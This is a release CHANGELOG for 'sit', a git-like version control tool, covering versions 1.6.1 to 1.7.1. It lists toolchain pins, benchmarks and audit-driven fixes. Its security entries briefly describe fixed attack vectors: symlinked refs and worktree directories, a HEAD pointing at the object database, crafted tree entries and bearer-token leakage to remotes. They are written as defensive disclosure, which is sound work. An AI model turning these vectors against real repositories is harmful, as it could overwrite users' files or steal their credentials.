### Fixed — stash message overread

`stash pop`'s "; the stash is kept" message passed 21 as the length of a 20-byte literal, writing one byte past it to stderr (`src/history.cyr:450`). It was caught by the write-length lint cyrius 6.7.11 added. No other `syscall(SYS_WRITE, …, "literal", N)` in the tree mismatches.

### Changed — cyrius pin 6.7.9 → **6.7.15**

| fold | 6.7.9 | 6.7.15 |
|---|---|---|
| patra | 1.16.0 | **1.16.5** |
| sigil | 3.13.11 | 3.13.12 |
| sankoch | 2.8.3 | 2.8.7 |
| sandhi | 1.10.9 | 1.13.1 |
| sakshi | 2.5.8 | 2.5.10 |
| bayan | 1.5.13 | 1.9.0 |

**patra moves five patches in the storage layer, so the on-disk format was A/B-tested again.** A repo written by the 1.7.0 build was read and extended by the 1.7.1 build, and the reverse, 27/27 each. The cases were the same as 1.7.0's: >1 MiB random and compressible blobs, a signed commit, an annotated tag, `reset --hard` byte-identity, `fsck`, `verify-commit` and a `file://` clone. No format change.

Changes in the range that touch sit:
- **patra 1.16.2:** the commit / fdatasync contract above. It also fixes:
  - acknowledged-row loss after a power loss in autocommit (sit uses none of the `ALTER` / `SELECT *` paths that lost rows)
  - a free list that could hand out a live page after a refused statement
  - a B-tree split that could drop other rows' index entries
- **patra 1.16.5:** a corrupt BYTES / TEXT chain reads as `PATRA_ERR_PAGE`, and its length as -1. `db_object_read_raw` already treats both as a failed read.
- **sankoch 2.8.6:** DEFLATE decodes long codes in bounded work and rejects the over-subscribed or incomplete code-length sets zlib rejects. This hardens the read of a hostile object or pack; valid zlib is unaffected.
- **sandhi 1.13.1:** a failed `sit serve` says why and no longer leaks its listen socket.
- **`dir_list` opens with `O_DIRECTORY`,** so a FIFO planted under `.sit/objects` no longer hangs the loose-object migration.
- **`args_init` reads `/proc/self/cmdline` to EOF** (it stopped at 2 MiB) into a heap buffer. The stack-lifetime hazard in [architecture 001](docs/architecture/001-args-stack-buffer-lifetime.md) no longer applies, so the note is marked obsolete and the octopus-merge comment that cited it is corrected.
- **TLS** for `https://` remotes and `serve --tls` is stricter: unsolicited or forbidden ServerHello / EncryptedExtensions extensions, trailing hello and signature bytes, and an ALPN pick the client never offered are all refused.
- **The compiler:**
  - 6.7.14 fixes a pair-return miscompile, the shape of sit's `var t, v = f()` destructures.
  - 6.7.11–6.7.13 add the write-length and constant-offset overrun lints. The stash message above was their only hit.

No other source change was needed for the build.

### Changed — roadmap re-slotted by target version

[`docs/development/roadmap.md`](docs/development/roadmap.md) is now organised by target version:
- **Patch slots:** 1.7.2 small correctness, 1.7.3 history walks, 1.7.4 resource bounds.
- **One section per planned minor:** 1.8.0 history ergonomics, 1.9.0 pack bundles + `gc`, 1.10.0 serving many repos, 1.11.0 `.git/` CLI parity, 1.12.0 CLI via cmdit.
- **1.x — unscheduled.**

Shipped items are deleted, and every line, count and version pin the remaining items cite was re-checked at 6.7.15. That includes the cmdit 1.4.0 migration map, which still compiles. Two upstream asks are closed:
- patra's `ORDER BY` / `DELETE` ask was fixed in patra 1.13.9.
- The sankoch match-finder ask is now its 2.9.1.

CLAUDE.md's roadmap convention now describes the version slots. Two durable rules were added:
- Check every patra write status before anything points at the row.
- Give every new object kind or ref / log location an `fsck` root, with a test that drops `.sit/logs` first.

**Benchmarks** (best of two quiet runs, 1.7.0 vs 1.7.1, [`docs/benchmarks/2026-10-19-v1.7.1.md`](docs/benchmarks/2026-10-19-v1.7.1.md)):

| bench | 1.7.0 | 1.7.1 |
|---|---:|---:|
| patra-open-close | 27.14 µs | 29.20 µs (+7.6%) |
| copy-objects-100 | 172.03 µs | 172.04 µs |
| sha256-64B | 756 ns | 743 ns |
| zlib-decompress-65536B | 343.43 µs | 344.55 µs |
| `clone-100commits` vs git | 4.82x | 4.45x (pass-to-pass noise) |
| `status-100files` vs git | 1.30x | 1.27x |

`patra-open-close` is the one move. It fits patra 1.16.2's header verification and checked syncs, but was not bisected. Everything else is flat, so the checked insert and commit statuses cost nothing measurable.

**Verification:**
- 425 unit, 274 integration and 15 fuzz pass.
- The poisoned-allocator unit, integration and fuzz runs pass, and the 0xA5 / 0x5A fill runs match.
- The on-disk A/B is 27/27 both ways.

## [1.7.0] — 2026-10-19 — cyrius 6.7.9; bearer tokens bound to remotes; unresolved conflicts refused at commit

The first 1.7.x minor carries the two follow-ons the 2026-10-19 audit ([`docs/audit/2026-10-19-audit.md`](docs/audit/2026-10-19-audit.md)) left as design work, plus the toolchain bump.

### Security — a bearer token goes only to a remote it is bound to (audit C3, [ADR 0014](docs/adr/0014-bearer-tokens-bound-to-remotes.md))

Through 1.6.4 the client sent `~/.sit/serve.token` (the token that guards your *own* `sit serve --require-auth`) to any http(s) remote that advertised bearer auth, and on every POST to any ssh remote. Pushing to a third-party or compromised server handed it that credential, and plain `http://` let it travel in cleartext to another host. Now:

- **`remote.<name>.tokenFile`** binds a token file to one remote (`~/` expands to `$HOME`). A configured file that fails to load is an error, never a silent "no token".
- **An unbound loopback http(s) remote** (127.0.0.0/8) still gets `~/.sit/serve.token`: it is this machine's own server. The single-machine workflow, and CI's push smoke, are unchanged.
- **Any other unbound remote gets no token.** The push is refused with a message naming the key to set.
- **No token travels over plain `http://` off this host**, bound or not.
- **ssh** carries a token only when the remote is bound.
- **Client and server share one loader, `token_file_load`.** It requires a regular file (no symlink), mode exactly 0600, and 16+ printable bytes. The client used to skip the mode and symlink checks.

**Migration:** to push with bearer auth to a non-loopback https remote or an ssh remote, bind it once. Loopback pushes need nothing.

```sh
sit config remote.<name>.tokenFile ~/.sit/serve.token
```

### Added — unresolved conflicts cannot be committed

A merge, cherry-pick, revert or rebase that stops on a conflict now records its conflicted paths in `.sit/CONFLICTS`.

- **The refusal.** `sit commit` and `sit rebase --continue` refuse while any recorded path:
  - still has a `<<<<<<< ` / `>>>>>>> ` line in the worktree or in the staged copy;
  - has a worktree resolution that was never `sit add`ed;
  - is deleted but still staged.

  Each offender is named with the command that fixes it.
- **Status.** `sit status` lists the paths under *Unmerged paths*.
- **Clearing.** A successful commit, `merge --abort`, `rebase --abort` / `--continue` and `reset --hard` clear the record.
- **The bare `=======` separator is not treated as a marker,** because setext headings legitimately use it.

Through 1.6.4 nothing stopped a commit of a file still holding markers once it was `sit add`ed. A commit with nothing resolved also silently kept HEAD's side of every conflict. 1.6.4 had already made the clean half of a conflicted merge survive (A3); this closes the other half.

### Changed — cyrius pin 6.6.20 → **6.7.9**

| fold | 6.6.20 | 6.7.9 |
|---|---|---|
| patra | 1.15.2 | **1.16.0** |
| sigil | 3.13.10 | 3.13.11 |
| sankoch | 2.8.1 | 2.8.3 |
| sandhi | 1.10.8 | 1.10.9 |
| sakshi | 2.5.7 | 2.5.8 |
| bayan | 1.5.12 | 1.5.13 |

**patra 1.16.0 is a minor bump in the storage layer, so the on-disk format was A/B-tested.** A repo written by the 1.6.4 build was read and extended by the 6.7.9 build, and the reverse, 27/27 each, covering:
- a 2.2 MB random blob and a >1 MiB compressible file
- a signed commit and an annotated tag
- `reset --hard` byte-identity, `fsck`, `verify-commit` and a `file://` clone

No format change.

Changes in the range that touch sit:
- **patra 1.16.0:**
  - WAL recovery now runs before every statement, so a crashed writer's journal is no longer truncated by the next `patra_begin`.
  - Five silent wrong answers now fail. None is on sit's path: `LIMIT 0`, `SUM` / `MIN` / `MAX` on non-INT, identifiers over 31 bytes, and `ORDER BY` on an unknown or BYTES column.
- **sigil 3.13.11:** `sha256` / `sha384` one-shots and `pem_decode_privkey` wipe their secrets.
- **The ssh transport's exec children** now start with default SIGPIPE / SIGXFSZ.
- **`tls_native_set_client_cert`** sizes its PEM decode by the input (sit's mTLS client uses PEM).

No source change was needed for the build. Unit, integration, fuzz, the poison A/B and `cyrius audit` all pass on the first try.

⚠ **Not in 6.7.9:** patra 1.16.1 / 1.16.2 fix three ways to lose acknowledged rows, and fdatasync failures being read as success. They fold at cyrius 6.7.11 and are worth taking with the next pin.

**Benchmarks** (best of two runs, 1.6.4 vs 1.7.0, [`docs/benchmarks/2026-10-19-v1.7.0.md`](docs/benchmarks/2026-10-19-v1.7.0.md)):

| bench | 1.6.4 | 1.7.0 |
|---|---:|---:|
| patra-open-close | 24.40 µs | 26.14 µs (+7.1%) |
| sha256-64B | 727 ns | 769 ns (+5.8%) |
| sha256-1024B | 3.52 µs | 3.41 µs |
| clone-100commits (head-to-head) | 64.89 ms | 66.61 ms (+2.6%) |

- The first two are the folds' own costs: patra's per-statement WAL probe, and sigil's context wipe, which is gone by 1 KiB.
- Everything else is within noise.

### Fixed

- **The server's token-file mode check read `st_uid` on aarch64.** `_serve_load_token` loaded `st_mode` at x86_64's hardcoded offset 24. That is the B11 class 1.6.4 fixed in the lstat guards and missed here: on arm64 every token failed the 0600 check, so `sit serve --require-auth` could not start. The shared `token_file_load` reads `STAT_MODE`.

### Verified

- **Unit:** **425 / 425** (was 413).
- **Integration:** **261 / 261** (was 244). Section 23 runs the token cases against a spy server that records every `Authorization` header, using a non-loopback address of the host for the off-host cases (skipped where none exists), plus the conflict-refusal flows. Against the 1.6.4 binary **9 of its assertions fail**, including "the off-host server saw no token at all".
- **Fuzz** is clean, and so is the **poison A/B** run on the bumped toolchain. The whole integration suite also passes against a poison-built binary, which covers both new features. `cyrius audit` is clean.
- **On arm64 under qemu:** the 1.6.4 build refuses a correct 0600 serve token ("must be mode 0600 … refusing to start"); 1.7.0 serves.
- **CI smoke steps,** run locally: all pass except ssh, which needs sshd and wasn't run.
- **Bundles:** both compile into a consumer probe. The new `_ssh_set_auth_token` call stays off every consumer-reachable path (architecture 006).

## [1.6.4] — 2026-10-19 — closing 1.6.x: short writes, and a P(-1) audit that found sixteen ways to lose data

The last 1.6.x patch. It carries the short-write fix and a full P(-1) hardening pass over everything changed since the 2026-08-18 audit, 1.4.0 → 1.6.3. Five area auditors found 66 issues, each reproduced, re-verified and red/green-tested:
- **16 HIGH:** all fixed.
- **21 MEDIUM:** 17 fixed, 1 partial.
- **29 LOW:** 23 fixed, 2 partial.
- **7 deferred** to the roadmap.

No CRITICAL. The full report is [`docs/audit/2026-10-19-audit.md`](docs/audit/2026-10-19-audit.md).

**The pattern:** almost every data-loss bug was a command skipping a check that a sibling command already made.
- `merge` refused a dirty tree; `cherry-pick` did not.
- `checkout` refused untracked files; `merge` did not.
- `reset` materialized before moving HEAD; `pull` did not.

The fixes move each check into the shared function, so commands added later inherit it.

### Security

- **Ref, HEAD and reflog writes no longer follow symlinks (E1).** A `.sit/` that came from elsewhere (tarball, shared checkout, CI workspace) could ship `refs/heads/main -> ~/somefile`; the next `sit commit` truncated that file, and `logs/HEAD -> X` appended reflog lines to X.
  - For repo-relative paths, `sf_write_all` now refuses a symlinked parent, removes whatever sits at the path, and creates the file `O_CREAT|O_EXCL`.
  - `sf_append_locked`, `sf_unlink`, `sf_rename` and `ensure_parent_dirs` refuse symlinked parents too.
- **Nothing is written or removed beyond a symlinked worktree directory (B8; CVE-2021-21300 / CVE-2024-32002 class).** With `docs -> /elsewhere` in the worktree, a pull or merge adding `docs/x` used to write `/elsewhere/x`, and a reset removing it deleted it there.
- **HEAD must name something under `refs/` (E2).** `ref: objects.patra` made the next commit overwrite the object database with 65 bytes.
- **`verify-tag` reports what was signed (E3).** A signed `v1.0` copied to `refs/tags/v2.1` used to verify as "good signature on tag v2.1". It now prints the signed name and target, and refuses a tag found under another name.
- **`verify-commit` requires a commit (E6).** It used to verify a tag object and pass unsigned commits.
- **Duplicate and out-of-order tree entries are dropped and reported (X1; Gitea CVE-2026-95106 class).** A tree naming `a` twice showed both blobs in `sit show` while checkout wrote the second, and `fsck` called it clean.
  - `parse_tree` requires strict git order.
  - `fsck` reports malformed entries and exits 1.
  - `build_tree` refuses to write a duplicate.
- **NTFS 8.3 names `GIT~1` / `SIT~1` are rejected (E12; CVE-2014-9390 / CVE-2019-1353 class).**
- **git read-mode ids are hex-gated before dispatch (D8).** A crafted `tree` value opened a file outside `.git/objects`.
- **Network hardening:**
  - **C1:** `sit serve` frees per-request buffers. 100 anonymous GETs of a 1 MiB object grew RSS from 4.9 to 107.8 MB; now 6.6 → 7.0 MB.
  - **C2:** `--tls` arms handshake and request deadlines. One trickling client held the single-threaded loop indefinitely; a second client is now served after 59 s.
  - **C4:** `http.sslVerify` is a strict boolean. `TRUE` / `on` silently meant TOFU, and an invalid value now refuses to connect.
  - **C5, C7:** ssh ref advertisements and object types are validated like their http siblings.
  - **C10:** plain-http reads time out after 30 s.
- **Terminal escapes in ref names, `config --list` and `remote list` are sanitized (E8, E9).**

### Fixed — data loss in ordinary use

- **Uncommitted work is never overwritten (A1, B6).** cherry-pick, revert, rebase, octopus merge and stash pop replaced uncommitted edits, which were never hashed and so could not be recovered. Fast-forward merge, pull and the conflict paths clobbered untracked files. A new `materialize_target_safe` refuses before writing anything; `reset --hard` and the abort paths keep the forced form.
- **The three-way merge no longer drops lines (A2).** Base `a b c`, ours `a B c`, theirs `a x b c` merged "cleanly" to `a B c`. A pure insert at the start of the other side's replace is now a conflict, in both orders.
- **A conflicted merge keeps its clean half (A3).** Clean results reached the worktree only, and `sit commit` / `rebase --continue` build from the index, so resolving the conflict and committing dropped every other change. The index is now staged with the clean results.
- **Octopus merge uses the right base (A4).** It merged each branch against the previous branch's tip, so a change HEAD had reverted came back. It now uses the best base against everything merged so far.
- **`stash pop` refuses on a moved HEAD (A5).** Popping restored the whole snapshot over every later commit and staged the undo.
- **`sit add` validates paths (B1).** `./a.txt` was committed into a `.` subtree no reader sees, and `..`, absolute and `.sit/` paths were staged too.
- **A file sit cannot hash is "changed", never "clean" (B2).** A 70 MB edit to a tracked file read as clean, and checkout replaced it with the committed 6 bytes.
- **checkout, pull and clone stop on a failed materialize (B3, B9).** HEAD used to move anyway, and pull moved it before materializing, leaving upstream-deleted files on disk.
- **Directory ↔ file changes check out (B4).** Emptied directories are removed, including by `sit rm`.
- **`sit add` caps files at the 16 MiB read ceiling (B5).** A 20 MB file used to commit and then break every checkout and clone of that commit.
- **Highly compressible objects read back (D1).** The 1000:1 inflate cap was below sankoch's own ratio (1006–1017:1 for 2–16 MiB of one byte), so `sit add` of a disk image wrote an unreadable blob. The cap is now 1100, above deflate's maximum.
- **`fsck --prune` keeps a shallow clone's fetched history (D2).** The walk stopped at `.sit/shallow` boundaries even with the parents present.
- **git read-mode reads each `.idx` / `.pack` once (D3).** It re-read every idx per object into the never-freed heap: 4 GB for `sit_repo_status` on 12,000 files, in owl's and thoth's process. A 3,000-file repo now peaks at 13 MB instead of 255 MB.
- **`fsck` agrees with the readers:**
  - a commit's `tree` is read through `parse_commit_body` (D4);
  - any ref the resolver accepts is a root (D9);
  - `--prune` refuses during a rebase, cherry-pick or revert (A9).
- **Rebase state is validated and tied to its branch (A6, A7).**
  - `--abort` after `checkout main` used to reset main to the feature tip.
  - A NUL-filled `REBASE_ORIG` emptied the worktree.
  - A CR in `rebase-todo` silently dropped the rest of the branch.
  - `--continue` refuses unstaged changes.
- **`reset --hard` / `checkout` to a non-commit refuses (E4).** Peeling a tag to a tree used to delete every tracked file.
- **`rewrite_index` is one transaction (B7).** A failure part-way left the index half old, half new.
- **Short writes are failures (W1).** `_wire_io_send`'s plain path made one `sock_send` and dropped the count. It now loops, every client caller checks the result, a failed TLS response closes the connection, and the ssh pipe writes loop too.

### Fixed — smaller

- **Correctness:**
  - `-U0` hunk headers start at the line before the change, so `patch` now round-trips (B12).
  - `/want` no longer answers 413 for objects over ~128 KiB (C8).
  - `do_fetch`'s walk-cap abort crashed pull and clone (C6).
  - Binary files are not line-merged (A12).
  - `_git_apply_delta` checks the base size and the 16 MiB result ceiling (D10, D5).
- **State and history:**
  - cherry-pick, revert and rebase steps write reflog entries (A10).
  - `CHERRY_PICK_HEAD` / `REVERT_HEAD` are cleared by commit, and octopus no longer adds duplicate parents (A15).
  - `@{N}` no longer wraps (E13).
  - `checkout` validates the branch name (E7).
  - A failed key write no longer locks `key generate` out (E15).
  - An unterminated sitsig line is ignored (E5).
- **Platform and limits:**
  - `blame` warns when a diff gives up (A13).
  - The `**` glob scan is charged to the step budget: a hostile 100-line ignore file went from 99.9 s to 1.3 s (B10).
  - lstat guards read `st_mode` at the per-target offset, so they were no-ops on aarch64 (B11).
  - The worktree walk goes through the repo-root seam (D7).
  - The pre-audit `parse_tree` / `fsck` items above (X1).

### Changed — commands that now refuse where they used to destroy data

There is no flag or API change, but these now exit 1 where 1.6.3 succeeded:
- cherry-pick, revert, rebase, octopus merge and stash pop over uncommitted work
- any switch over an untracked file in the way
- writes or removals beyond a symlink
- `stash pop` after HEAD moved
- `sit add` of an invalid path, or of a file over 16 MiB
- `reset --hard` / `checkout` to a non-commit
- `fsck --prune` mid-rebase
- an invalid `http.sslVerify`
- `verify-tag` of a renamed tag, and `verify-commit` of a tag

`fsck` exits 1 on malformed tree entries. One integration test asserted the old behaviour (a second `stash pop` over uncommitted work) and now asserts the refusal.

### Changed — cleanliness

- **`cyrius audit` passes for the first time.**
  - fmt clean.
  - lint clean across `src/` and `tests/`: ten long fixture literals carry `#skip-lint`.
  - docs complete: 185 undocumented functions → 0, with `sit_version_string`'s comment now emitted by `scripts/gen-version.sh`.
- A sit-local `eprint3` replaces hand-counted literal lengths at the sites touched; two remaining mis-counts were fixed.
- **Dead code:**
  - The unreachable TLS-connect blocks in the three plain-http client paths are removed (those paths return early through the https keep-alive path).
  - `sf_mkdir` / `sf_stat` stay, as the 2026-08-17 closeout decided.
  - The floor of functions unreachable from `main` is the public `sit_*` API, the `build_*commit` wrappers, the `delta.cyr` generator (staged for `gc`), and the API helpers `_status_push` / `_blob_differs_from_file`.
- **Architecture note 005's "single-pass bundle" ordering is obsolete.** `object_db.cyr` calls functions from later modules and the bundles compile on cyrius 6.6.2, 6.6.6 and 6.6.20. ADR 0013 is corrected to match, and no longer calls owl a read-profile "candidate", since it already is one.
- **The consumer bundles use only public stdlib API.** `sit_write_full` replaces stdlib-internal `_io_write_full`, which cyrius 6.6.2 (owl's pin) does not have. Found by the downstream check.

### Deferred (roadmap → *Deferred from the 2026-10-19 audit*)

- **Design work:**
  - The bearer token is not bound to a remote (C3).
  - rebase walks first parents only (A8).
  - git packs over 64 MiB or with deltas deeper than 64 are unreadable (D6).
  - The 255-byte index path column (B7, rest).
  - A ~3 KB-per-request serve residual that needs a request arena (C1, rest).
- **Follow-ons and LOWs:**
  - Three-way `stash pop`.
  - Refusing to commit unresolved conflict markers.
  - An ssh read timeout.
  - `add` honouring dir-only and nested ignores.
  - A `\ No newline at end of file` marker.
  - C1-control / bidi escaping.
  - `describe` parity.

### Verified

- **Unit:** **413 / 413** (was 383).
- **Integration:** **244 / 244** (was 207). The new section 22 has one scenario per repro-confirmed finding; **33 of its assertions fail on 1.6.3**.
- **Fuzz:** 15 harnesses, no crashes. Lint and `cyrius audit` are clean.
- **New: poisoned-allocator runs** (cyrius 6.6.18 `CYRIUS_POISON=1`, now a CI step). Unit, integration (against a poison-built binary) and fuzz A/B ran clean, with byte-identical A/B output.
  - Plain fuzzing cannot see a heap overflow that stays in mapped memory: re-injecting 1.4.7's `parse_tree` overflow still prints "no crashes".
  - Under poison it exits 86 at the first overflow.
  - The A/B fill comparison is what surfaces overreads.
- **CI smoke steps,** run locally: all pass except ssh, which needs sshd and wasn't run.
- **Builds:** x86_64 (plain and DCE), `--aarch64`, and `--agnos` (plain and DCE), all from a clean `lib/`. The arm64 symlink guard was checked under qemu.
- **Downstream:**
  - **owl** (cyrius 6.6.2) builds and passes its tests against the new `dist/sit-read.cyr`.
  - **thoth** (6.6.6) builds on x86_64 and aarch64 and passes 2,330 / 2,331. The one failure is its own "sit-read pinned at 1.6.2" assertion, which flips when it re-vendors.
- **Micro-benchmarks** (best of two runs, 1.6.3 vs 1.6.4): flat. All are within ±4% except `tree_flat_path_valid` at +7.2% (609 → 653 ns per path, consistent across runs). Snapshot: [`docs/benchmarks/2026-10-19-v1.6.4.md`](docs/benchmarks/2026-10-19-v1.6.4.md).

## [1.6.3] — 2026-10-19 — cyrius 6.6.20; the full bundle compiles into consumers again

### Changed — cyrius pin 6.6.2 → **6.6.20**

The pin selects every dependency sit has ([ADR 0012](docs/adr/0012-deps-pinned-through-the-toolchain.md)), so this is also the dependency refresh:

| fold | 6.6.2 | 6.6.20 |
|---|---|---|
| sigil | 3.12.16 | **3.13.10** |
| sankoch | 2.7.14 | **2.8.1** |
| patra | 1.14.1 | **1.15.2** |
| sandhi | 1.9.16 | **1.10.8** |
| sakshi | 2.5.1 | 2.5.7 |
| bayan | 1.5.5 | 1.5.12 |

These are minor bumps in the hashing, compression and storage layers, so the on-disk format was **A/B-tested rather than skimmed**. A repo written by the 6.6.2 build was read and extended by the 6.6.20 build, and the reverse. Coverage: a 2.2 MB random blob and a >1 MiB compressible file, which crosses sankoch's block boundary, plus nested paths, a signed commit, an annotated tag, `fsck`, `verify-commit`, `reset --hard` byte-identity and a `file://` clone. **27/27 in each direction.** No storage-format change.

Upstream fixes sit picks up without source changes:

- **io**: `file_write_all` no longer reports a short write as success, and `file_read_all` returns a negative errno instead of a prefix of the file on a read error. Every sit caller already rejects a short or negative read.
- **net / tls**: server writes use `MSG_NOSIGNAL`, so a peer that disconnects mid-response can no longer kill `sit serve` with SIGPIPE. Native TLS no longer spins on an unbounded ChangeCipherSpec loop.
- **patra**: the CSPRNG-failure fallback for database ids and WAL salts no longer collides for two processes started in the same second. The WAL's `O_NOFOLLOW` now holds on aarch64.
- **compiler**: several silent miscompiles fixed (a nested `continue` bound to the wrong loop, narrow-store widths, per-call slots that were shared across threads).

Contract changes in the range were checked against sit's call sites, and none apply. sit never spawns SSH under a deadline, so the new `setsid` behaviour doesn't reach it. The TLS accept loop already expects the now-uniform blocking sockets, and no code walks a hashmap while inserting.

**`ed25519-sign` is ~2× slower, on purpose.** sigil 3.13 re-derives the public key from the seed on every sign and compares it in constant time against the stored half. That closes the "double public key" signing oracle, where signing with a mismatched public half leaks the private key. sit derives `sk` from the seed one line before signing, so the new `-1` mismatch return cannot fire at its call site. Verify is unchanged.

| bench (`tests/sit.bcyr`) | 6.6.2 | 6.6.20 |
|---|---:|---:|
| ed25519-sign | 885 µs | **1.727 ms** |
| ed25519-verify | 5.050 ms | 5.116 ms |
| sha256-65536B | 181.4 µs | 183.7 µs |
| zlib-compress-65536B | 1.019 ms | 1.002 ms |
| zlib-decompress-65536B | 330.3 µs | 331.5 µs |
| blob-hash-1048576B | 4.516 ms | 4.574 ms |
| lcs-diff-4000x4000 | 488.2 ms | 492.4 ms |

The sign row reproduced across three runs per toolchain (877–885 µs vs 1.725–1.735 ms). All 25 benchmarks were compared; everything outside the sign row is within ±7%, except `tree_flat_path_valid` at −12% (faster).

**`cyrius distlib` output changed shape.** Each bundle now opens with a compile-verified `include "lib/…"` requires block, and the `.deps` sidecar holds only the leaves that verify derives: `dist/sit.deps` 39 → 19, `dist/sit-read.deps` 18 → 15. This is generated output, with no change to either module list.

### Fixed

- ⛔ **`dist/sit.cyr` did not compile into any consumer on 6.6.20.** `serve.cyr` passes `&serve_handle_request` to the server loop. An address-taken function is a reachability root, so `serve_handle_request` → `_serve_send_status` → `_wire_io_send` is live in **every** program that includes the full bundle, including one that never serves. `_wire_io_send` / `_wire_io_recv` were defined in `wire_https.cyr`, which is deliberately in neither `[lib]` profile.

  Through 6.6.8 the compiler let that through: an earlier reference from an unreachable function masked the reachable one, leaving a binary that would trap if the path ever ran. 6.6.9 closed that hole, so every consumer build now ends in `refusing to emit binary with 1 reachable undefined function(s)`.

  The two helpers are plain-or-TLS socket I/O shared by the HTTP client and the server. They now live in `wire_http.cyr`. The TLS handshake (`_wire_https_connect`) and the TOFU pin store stay in `wire_https.cyr`, outside the bundles. The read profile (thoth) carries neither `wire_http` nor `serve` and was unaffected. The constraint is written up as [architecture 006](docs/architecture/006-bundle-closure.md).

- **The integration suite reported a bundle that would not compile as a skip.** If `cyrius` was on `PATH` but `tests/integration/git_probe.cyr` failed to build against `dist/sit.cyr`, `run.sh` printed `SKIP: library-API probe unavailable (cyrius toolchain not found)`. CI would have passed the broken bundle above with that message. A build failure with a toolchain present is now a **FAIL** that prints the compiler's refusal. Red/green verified: against the 1.6.2 bundle it fails, 203 passed / 1 failed; against this one it passes, 207 / 0.

### Changed — `cyrius.cyml` is a manifest again

The manifest had accumulated ~100 lines of rationale and release history in comments: why the folded deps are not git blocks, what the read profile keeps and drops, which cyrius release fixed which `mutex_*` duplicate, and the folded versions as of 6.5.24. It now holds keys and values only. The durable reasoning moved to where the docs tree says it belongs:

- [ADR 0012](docs/adr/0012-deps-pinned-through-the-toolchain.md): why first-party deps are pinned through the toolchain, and why every reachable stdlib module is declared explicitly.
- [ADR 0013](docs/adr/0013-dist-bundle-profiles.md): the two bundle profiles, their membership rules and their deliberately unresolved symbols.
- [architecture 006](docs/architecture/006-bundle-closure.md): the reachability constraint above.

History stays here in the CHANGELOG, and versions in `state.md`. `CLAUDE.md` gains the rule, and the CI comment that pointed at the old manifest note now points at ADR 0012. `cyrius deps` resolves an identical `cyrius.lock` from the stripped manifest.

### Verified

- `cyrius build` **x86_64**, `CYRIUS_DCE=1`, and **`--aarch64`**: all `OK`.
- Unit **383 / 383**. Integration **207 / 207**, up from 203 + 1 silent skip on 6.6.20 before the fix.
- Fuzz: 15 harnesses, no crashes (`want_frame_decoder` 10M rounds).
- Lint: 0 warnings across all 28 `src/*.cyr`.
- `dist/sit.cyr` and `dist/sit-read.cyr` regenerated; each compiles into a consumer probe. cmdit 1.3.0 and 1.4.0 dists also compile on 6.6.20 (roadmap CLI item).

## [1.6.2] — 2026-08-23 — arm64 builds again: two legacy syscall constants that do not exist on aarch64

### Changed — cyrius pin 6.5.31 → **6.6.2**

cyrius 6.6.0 flipped `Result` / `Option` / `Either` declared `: stack` to a value form — a payload
variant returns a `(tag, payload)` register pair and allocates nothing; `payload()` is gone. 6.6.2
is the repair release.

15 declarations split across `src/` and the test/fuzz entries. Fully mechanical: no propagation
traps (`return res;` on an Err path), no reassignment sites, and no `callptr` Results — the three
shapes that need hand work elsewhere in the sweep.

### Fixed — the manifest's `test` key pointed at a file that never existed

`cyrius.cyml` declared `test = "src/test.cyr"`. That path is absent at HEAD and in every earlier
commit. CI never noticed because its Test step names `tests/sit.tcyr` explicitly, so the stale key
was only reachable via a bare `cyrius test`, which failed with `no such file`. Repointed at the
real suite.

### Fixed

- ⛔ **`SYS_RENAME` broke every aarch64 consumer of the read bundle.**
  `sf_rename` (`src/index.cyr`) named the constant directly on its non-AGNOS
  arm — `syscall(SYS_RENAME, old, new)`. **arm64 Linux has no `rename`
  syscall**; it was never given one. `lib/syscalls_aarch64_linux.cyr` therefore
  defines only `SYS_RENAMEAT = 38` and implements the 2-arg `sys_rename` as
  `sys_renameat(AT_FDCWD, old, AT_FDCWD, new)`. Naming the constant meant
  `error: undefined variable 'SYS_RENAME'` — a **hard build failure**, not a
  warning — for anyone compiling `dist/sit-read.cyr` with `--aarch64`.

  Two things made this worse than it looks. The check is **static, not
  reachability-based**, so it fired even though `sf_rename` is reachable only
  from `sit mv`, which a read-only consumer never calls — the bundle would not
  compile over dead code. And `src/index.cyr` is in **both** `[lib]` and
  `[lib.read]`, so the breakage reached the lean read profile that exists
  precisely for report-only consumers. Found by thoth, whose aarch64 build went
  green → `FAIL` on adopting 1.6.1.

  Now `sys_rename(old, new)`. The stdlib wrapper is 2-arg and present on x86_64
  Linux, aarch64 Linux **and** macOS, so one arm covers all three; the AGNOS arm
  keeps its own 4-arg `syscall(SYS_RENAME, old, oldlen, new, newlen)`, which is
  a genuinely different ABI and the reason the two forms are split textually.

- ⛔ **`SYS_ACCESS` broke sit's own aarch64 binary**, the same root cause one
  file over. `_wire_ssh_find` (`src/wire_ssh.cyr`) probed for an executable
  `ssh` with `syscall(SYS_ACCESS, cand, 1)`; **arm64 Linux has no `access`
  syscall** either, only `faccessat`, which is why
  `lib/syscalls_aarch64_linux.cyr` defines `SYS_FACCESSAT` and implements
  `sys_access` as `faccessat(AT_FDCWD, path, mode, 0)`. Now `sys_access(cand, 1)`.
  `wire_ssh.cyr` is in neither `[lib]` profile, so no consumer bundle carried
  this one — but `cyrius build --aarch64 src/main.cyr` failed on it, so **sit
  had no working arm64 build at all**. It does now.

  The `#ifndef CYRIUS_TARGET_AGNOS` gate stays: the agnos syscalls peer defines
  no `sys_access` in any form, so the probe must remain textually absent there
  rather than merely unreachable.

**The lesson generalises past these two sites**: a raw `syscall(SYS_FOO, ...)`
is a portability claim, and for the legacy pre-`*at` file syscalls it is a claim
arm64 does not honour. The stdlib's `sys_*` wrappers exist to absorb exactly
that difference. Reach for the wrapper unless the ABI genuinely differs per
target — as AGNOS's `rename` arity does.

### Verified

- `cyrius build src/main.cyr` **and** `cyrius build --aarch64 src/main.cyr` both
  `OK` (the latter for the first time).
- Suite green: **383 + 1**, unchanged — the two changed lines are on the `sit mv`
  and SSH-transport paths, so the fix is a portability change with no behavioural
  delta on x86_64, where both wrappers compile to the same syscall they replaced.
- `dist/sit.cyr` and `dist/sit-read.cyr` regenerated (both profiles carry
  `index.cyr`).

## [1.6.1] — 2026-08-20 — the index churn was sit's bug; delta generation lands

### Fixed

- ⚠ **`.sit/index.patra` grew without bound, and it was `rewrite_index`, not
  patra.** 1.6.0 reported this residual and attributed it to B-tree index-page
  churn upstream. That attribution was **wrong**, and the A/B that settles it is
  one line: run the same 80 checkout round-trips against a table with **no**
  `entries(path)` index and the file is **flat at 44 KB**, while with the index
  it goes 56 → 540 KB. patra's page reclamation (1.13.9) works exactly as
  intended; the growth was sit's own write volume feeding the B-tree.

  `rewrite_index` did `DELETE FROM entries` + re-insert **every** row, so a
  checkout that changes one file rewrote all N — 2N row operations to express a
  one-row change. It now applies the **difference**: only paths that were added,
